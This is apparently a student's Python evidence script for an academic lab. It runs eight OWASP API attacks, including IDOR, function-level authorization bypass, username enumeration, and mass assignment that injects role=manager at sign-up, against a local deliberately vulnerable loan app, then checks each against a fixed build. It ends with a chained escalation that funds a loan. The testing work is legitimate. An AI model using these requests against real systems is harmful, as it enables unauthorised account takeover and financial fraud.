"""
Evidence suite for all eight findings (authorised academic lab, UOWD Assessment
Task 3). Talks only to the local LoanDesk target on 127.0.0.1:5000.

For each finding it runs the same test against the vulnerable build and then a
fixed build, and records the request and response for both. That before/after
pair is the graded evidence: the test succeeds against the vulnerable build and
is refused against the fix.

The last section is the second finding taken end to end: it chains the
registration mass-assignment flaw into full control of the loan workflow, then
shows the fix stops it at the first step.

Standard library only. Run the app first (python app.py), then this script.
Output is printed and saved to evidence_all_findings.txt.
"""

import datetime
import json
import urllib.error
import urllib.request

BASE = "http://127.0.0.1:5000"
OUT = "evidence_all_findings.txt"
_lines = []


def log(x=""):
    print(x)
    _lines.append(x)


def call(method, path, token=None, body=None, ticket=None):
    data = json.dumps(body).encode() if body is not None else None
    req = urllib.request.Request(BASE + path, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    if ticket:
        req.add_header("X-Workflow-Ticket", ticket)
    try:
        with urllib.request.urlopen(req) as r:
            return r.status, json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        try:
            return e.code, json.loads(e.read().decode())
        except Exception:
            return e.code, {}
    except urllib.error.URLError:
        log("ERROR: cannot reach the target. Is app.py running on 127.0.0.1:5000?")
        raise SystemExit(1)


def resp_headers(path, token=None):
    req = urllib.request.Request(BASE + path, method="GET")
    if token:
        req.add_header("Authorization", "Bearer " + token)
    try:
        with urllib.request.urlopen(req) as r:
            return dict(r.headers)
    except urllib.error.HTTPError as e:
        return dict(e.headers)


def set_mode(m):
    call("POST", "/mode", body={"mode": m})


def reset():
    call("POST", "/reset")


def login(user, pw):
    _, d = call("POST", "/login", body={"username": user, "password": pw})
    return d.get("token")


def show(method, path, status, data, note=""):
    body = json.dumps(data)
    if len(body) > 160:
        body = body[:157] + "..."
    log(f"    {method} {path}")
    log(f"      -> {status}  {body}")
    if note:
        log(f"      {note}")


def bob_loan_id(mgr):
    _, d = call("GET", "/loans", mgr)
    for loan in d.get("loans", []):
        if loan["applicant"] == "bob":
            return loan["loan_id"]
    return 1


def heading(n, title, owasp, cwe):
    log("")
    log("=" * 74)
    log(f"FINDING {n}: {title}")
    log(f"  OWASP {owasp}   |   {cwe}")
    log("=" * 74)


APPLICANT = ("alice", "alice-lab-pw")


def finding_workflow():
    heading(1, "Workflow authorization bypass",
            "API6:2023 Unrestricted access to sensitive business flows", "CWE-841")
    log("Test: apply, then call release straight away, skipping risk check and approval.")
    for mode in ("vulnerable", "basic", "ticket"):
        reset(); set_mode(mode)
        tok = login(*APPLICANT)
        _, ap = call("POST", "/loans", tok,
                     {"amount": 7500, "age": 30, "income": 60000, "has_assets": False, "asset_value": 0})
        lid = ap["loan_id"]
        st, d = call("POST", f"/loans/{lid}/release", tok)
        verdict = "ATTACK SUCCEEDS, funds released" if st == 200 else "blocked by the fix"
        log(f"  [{mode}]")
        show("POST", f"/loans/{lid}/release", st, d, verdict)


def finding_bfla():
    heading(2, "Broken function-level authorization",
            "API5:2023 Broken function level authorization", "CWE-285")
    log("Test: an applicant calls a manager-only step (approve) on their own loan.")
    for mode in ("vulnerable", "basic"):
        reset(); set_mode(mode)
        tok = login(*APPLICANT)
        _, ap = call("POST", "/loans", tok,
                     {"amount": 7500, "age": 30, "income": 60000, "has_assets": False, "asset_value": 0})
        lid = ap["loan_id"]
        st, d = call("POST", f"/loans/{lid}/approve", tok)
        verdict = "ATTACK SUCCEEDS, applicant ran a manager step" if st == 200 else "blocked by the role check"
        log(f"  [{mode}]")
        show("POST", f"/loans/{lid}/approve", st, d, verdict)


def finding_idor():
    heading(3, "Broken object-level authorization (IDOR)",
            "API1:2023 Broken object level authorization", "CWE-639")
    log("Test: applicant alice reads applicant bob's loan by its id.")
    for mode in ("vulnerable", "basic"):
        reset(); set_mode(mode)
        mgr = login("manager", "manager-lab-pw")
        bid = bob_loan_id(mgr)
        tok = login(*APPLICANT)
        st, d = call("GET", f"/loans/{bid}", tok)
        owner = d.get("applicant")
        verdict = (f"ATTACK SUCCEEDS, read {owner}'s loan" if st == 200
                   else "blocked, not the owner")
        log(f"  [{mode}]")
        show("GET", f"/loans/{bid}", st, d, verdict)


def finding_data_exposure():
    heading(4, "Excessive data exposure",
            "API3:2023 Broken object property level authorization", "CWE-213")
    log("Test: inspect the loan read for financial fields the screen never shows.")
    for mode in ("vulnerable", "basic"):
        reset(); set_mode(mode)
        mgr = login("manager", "manager-lab-pw")
        bid = bob_loan_id(mgr)
        tok = login(*APPLICANT)
        st, d = call("GET", f"/loans/{bid}", tok)
        prof = d.get("applicant_profile")
        if prof:
            verdict = (f"ATTACK SUCCEEDS, profile leaked: income {prof.get('income')}, "
                       f"credit {prof.get('credit_score')}, debt {prof.get('existing_debt')}")
        else:
            verdict = "no profile returned, only the fields the client needs"
        log(f"  [{mode}]")
        show("GET", f"/loans/{bid}", st, d, verdict)


def finding_mass_assignment():
    heading(5, "Mass assignment",
            "API3:2023 Broken object property level authorization", "CWE-915")
    log("Test: sign up with role=manager in the request body.")
    for mode in ("vulnerable", "basic"):
        reset(); set_mode(mode)
        st, d = call("POST", "/register",
                     body={"username": f"mallory_{mode}", "password": "x", "role": "manager"})
        got = d.get("role")
        verdict = ("ATTACK SUCCEEDS, signed up as manager" if got == "manager"
                   else f"server forced role to {got}")
        log(f"  [{mode}]")
        show("POST", "/register", st, d, verdict)


def finding_username_enum():
    heading(6, "Username enumeration",
            "API2:2023 Broken authentication", "CWE-204")
    log("Test: try to register an existing username and read the message.")
    for mode in ("vulnerable", "basic"):
        reset(); set_mode(mode)
        st, d = call("POST", "/register", body={"username": "alice", "password": "x"})
        msg = d.get("error", "")
        verdict = ("ATTACK SUCCEEDS, message confirms the account exists"
                   if "alice" in msg else "generic message, existence not confirmed")
        log(f"  [{mode}]")
        show("POST", "/register", st, d, verdict)


def finding_rate_limit():
    heading(7, "Missing login rate limiting",
            "API4:2023 Unrestricted resource consumption", "CWE-307")
    log("Test: send six wrong-password logins for one account.")
    for mode in ("vulnerable", "basic"):
        reset(); set_mode(mode)
        statuses = []
        for i in range(6):
            st, _ = call("POST", "/login", body={"username": "alice", "password": f"wrong-{i}"})
            statuses.append(st)
        blocked = statuses.count(429)
        verdict = (f"ATTACK SUCCEEDS, all six processed, none blocked" if blocked == 0
                   else f"blocked after the limit, {blocked} of 6 returned 429")
        log(f"  [{mode}]")
        log(f"    POST /login x6 (wrong password)")
        log(f"      -> statuses {statuses}")
        log(f"      {verdict}")


def finding_misconfig():
    heading(8, "Security misconfiguration",
            "API8:2023 Security misconfiguration", "CWE-16")
    log("Test: trigger a server error and read the response.")
    for mode in ("vulnerable", "basic"):
        reset(); set_mode(mode)
        tok = login(*APPLICANT)
        st, d = call("GET", "/debug/boom", tok)
        verbose = bool(d.get("type"))
        verdict = (f"ATTACK SUCCEEDS, internal detail leaked ({d.get('type')})"
                   if verbose else "generic error, no internal detail")
        log(f"  [{mode}]")
        show("GET", "/debug/boom", st, d, verdict)
        sec = ("X-Content-Type-Options", "X-Frame-Options", "Referrer-Policy")
        hdrs = resp_headers("/loans", tok)
        present = [h for h in sec if h in hdrs]
        log(f"      security headers present: {present if present else 'none, all three missing'}")
        log(f"      (this is what the ZAP passive scan reports for this finding)")


def chained_impact():
    log("")
    log("=" * 74)
    log("SECOND FINDING, END TO END: mass assignment to full workflow control")
    log("  Shows the business impact of finding 5 by chaining it with the workflow.")
    log("=" * 74)
    log("Chain: sign up as a manager, then approve and release an applicant's loan.")
    for mode in ("vulnerable", "basic"):
        reset(); set_mode(mode)
        log(f"  [{mode}]")
        # an ordinary applicant files a loan
        atok = login(*APPLICANT)
        _, ap = call("POST", "/loans", atok,
                     {"amount": 50000, "age": 28, "income": 30000, "has_assets": False, "asset_value": 0})
        lid = ap["loan_id"]
        # step 1: sign up with an elevated role
        st, d = call("POST", "/register",
                     body={"username": f"attacker_{mode}", "password": "x", "role": "manager"})
        show("POST", "/register", st, d, f"role granted: {d.get('role')}")
        if d.get("role") != "manager":
            log("      chain stops here, the escalation was refused")
            continue
        mtok = login(f"attacker_{mode}", "x")
        # step 2: drive the applicant's loan through to funded
        s1, d1 = call("POST", f"/loans/{lid}/risk-check", mtok)
        s2, d2 = call("POST", f"/loans/{lid}/approve", mtok)
        s3, d3 = call("POST", f"/loans/{lid}/release", mtok)
        show("POST", f"/loans/{lid}/risk-check", s1, d1)
        show("POST", f"/loans/{lid}/approve", s2, d2)
        show("POST", f"/loans/{lid}/release", s3, d3)
        final = d3.get("status")
        if final == "FUNDED":
            log("      IMPACT: a self-registered account moved a loan to FUNDED with no real manager.")
        else:
            log("      the chain did not reach FUNDED")


def main():
    stamp = datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    log("LoanDesk evidence suite (authorised local lab, 127.0.0.1)")
    log(f"Run time: {stamp}")
    log("Each finding is run against the vulnerable build and a fixed build.")
    finding_workflow()
    finding_bfla()
    finding_idor()
    finding_data_exposure()
    finding_mass_assignment()
    finding_username_enum()
    finding_rate_limit()
    finding_misconfig()
    chained_impact()
    reset(); set_mode("vulnerable")
    log("")
    log("Lab reset to the vulnerable build.")
    with open(OUT, "w", encoding="utf-8") as fh:
        fh.write("\n".join(_lines) + "\n")
    log(f"\nTranscript saved to {OUT}")


if __name__ == "__main__":
    main()
